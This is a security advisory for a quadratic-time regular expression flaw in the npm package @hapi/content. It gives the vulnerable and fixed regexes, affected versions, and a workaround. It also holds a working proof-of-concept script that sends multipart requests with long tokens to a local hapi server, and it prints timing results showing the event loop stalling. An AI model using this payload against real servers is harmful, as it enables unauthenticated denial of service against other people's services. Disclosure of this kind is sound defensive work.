---
id: "ghsa-8494-f6mr-cjpv"
title: "GHSA-8494-f6mr-cjpv: @hapi/content: quadratic-time parsing of Content-Disposition parameters allows denial of service"
aliases:
  - "GHSA-8494-f6mr-cjpv"
  - "CVE-2026-119202"
order: 79738969
ghsa:
  id: "GHSA-8494-f6mr-cjpv"
  severity: "HIGH"
  published: "2026-10-30T23:10:13Z"
  modified: "2026-10-30T23:10:13Z"
  ecosystems:
    - "npm"
  packages:
    - "@hapi/content"
    - "content"
  cwes:
    - "CWE-1333"
---

# GHSA-8494-f6mr-cjpv: @hapi/content: quadratic-time parsing of Content-Disposition parameters allows denial of service

| Field | Value |
| --- | --- |
| Advisory | GHSA-8494-f6mr-cjpv |
| Aliases | CVE-2026-119202 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-1333](https://cwe.mitre.org/data/definitions/1333.html) |
| Published | 2026-10-30T23:10:13Z |
| Modified | 2026-10-30T23:10:13Z |
| Reviewed by GitHub | 2026-10-30T23:10:13Z |
| Published by NVD | 2026-10-29T21:17:19Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | @hapi/content | introduced 0, fixed 6.0.3 | \<= 6.0.2 |
| npm | content | introduced 3.0.6, last_affected 4.0.6 |  |

## Details

##### Summary

`Content.disposition()` takes quadratic time when a `Content-Disposition` parameter contains a long token without `=`. One unauthenticated multipart request can block the Node.js event loop for several minutes.

##### Details

`Content.disposition()` reads the parameters with a global regular expression in `String.prototype.replace()`:

```js
/([^\=\*\s]+)(\*)?\s*\=\s*(?:([^;'"\s]+\'[\w-]*\'[^;\s]+)|(?:\"([^"]*)\")|([^;\s]*))/g
```

The parameter name part `([^\=\*\s]+)` has no anchor. When a run of name characters has no `=` after it, the match attempt reads the full run and fails. The global scan then starts again at the next character and reads the remaining run again. The total time is proportional to the square of the run length.

`@hapi/pez` calls `Content.disposition()` on the header of every part in a `multipart/form-data` body. In hapi, this occurs on each route with `payload.multipart` enabled, before the route handler and before any validation. The only size limit is the route `payload.maxBytes`, which is 1 MB by default.

The fix adds an alternative that matches the full run of name characters when no `=` follows it. The scan then continues after the run, and the callback ignores this match. A match attempt that starts later in the same run always fails in the same way, so the parse result does not change. The parse time is now linear.

```js
/([^\=\*\s]+)(\*)?\s*\=\s*(?:([^;'"\s]+\'[\w-]*\'[^;\s]+)|(?:\"([^"]*)\")|([^;\s]*))|[^\=\*\s]+/g
```

Every release from `3.0.6` (published as `content`) up to and including `@hapi/content` `6.0.2` is affected.

Workarounds: none that removes the risk, upgrade required. To reduce the delay for each request until you upgrade, set a low `payload.maxBytes` on routes that accept multipart payloads. A token of 64 KB still blocks the process for more than 1 second.

##### Proof of concept

Install `@hapi/hapi` with `@hapi/content` `6.0.2`, then run:

```js
const Hapi = require('@hapi/hapi');
const Net = require('net');

const attack = (port, n) => new Promise((resolve) => {

    const body = `--x\r\nContent-Disposition: form-data; name="f"; ${'a'.repeat(n)}\r\n\r\nv\r\n--x--\r\n`;
    const req = `POST /upload HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: multipart/form-data; boundary=x\r\nContent-Length: ${Buffer.byteLength(body)}\r\nConnection: close\r\n\r\n${body}`;
    const start = process.hrtime.bigint();
    let res = '';
    const socket = Net.connect(port, '127.0.0.1', () => socket.write(req));
    socket.on('data', (chunk) => res += chunk);
    socket.on('close', () => resolve(`${n} byte token  HTTP ${res.split(' ')[1]}  ${(Number(process.hrtime.bigint() - start) / 1e9).toFixed(3)} s`));
});

(async () => {

    const server = Hapi.server({ host: '127.0.0.1', port: 7001 });
    server.route({
        method: 'POST',
        path: '/upload',
        options: {
            auth: false,
            payload: { multipart: { output: 'data' }, parse: true }
        },
        handler: () => ({ ok: true })
    });

    await server.start();
    for (const n of [32000, 64000, 128000]) {
        console.log(await attack(7001, n));
    }

    await server.stop();
})();
```

With `@hapi/content` `6.0.2`, the time increases by approximately four for each doubling of the token. During each request, the server does not answer other clients:

```text
32000 byte token  HTTP 200  0.424 s
64000 byte token  HTTP 200  1.670 s
128000 byte token  HTTP 200  7.173 s
```

The reporter measured 542 seconds for a token of 1,024,000 bytes, which is near the default `payload.maxBytes`.

With `@hapi/content` `6.0.3`:

```text
32000 byte token  HTTP 200  0.011 s
64000 byte token  HTTP 200  0.003 s
128000 byte token  HTTP 200  0.004 s
1024000 byte token  HTTP 200  0.013 s
```

##### Impact

This is a denial of service through slow regular expression processing. It affects every hapi server with a route that accepts multipart payloads, and every application that gives untrusted headers to `Content.disposition()`. An unauthenticated attacker sends one upload request of normal size, and the Node.js process stops answering all clients for seconds to minutes. A small number of these requests keeps the service unavailable.

## References

- WEB: <https://github.com/hapijs/content/security/advisories/GHSA-8494-f6mr-cjpv>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-119202>
- WEB: <https://github.com/hapijs/content/commit/0993851dc7234976a3fce3a7c31662b213c940fd>
- PACKAGE: <https://github.com/hapijs/content>
- WEB: <https://github.com/hapijs/content/releases/tag/v6.0.3>
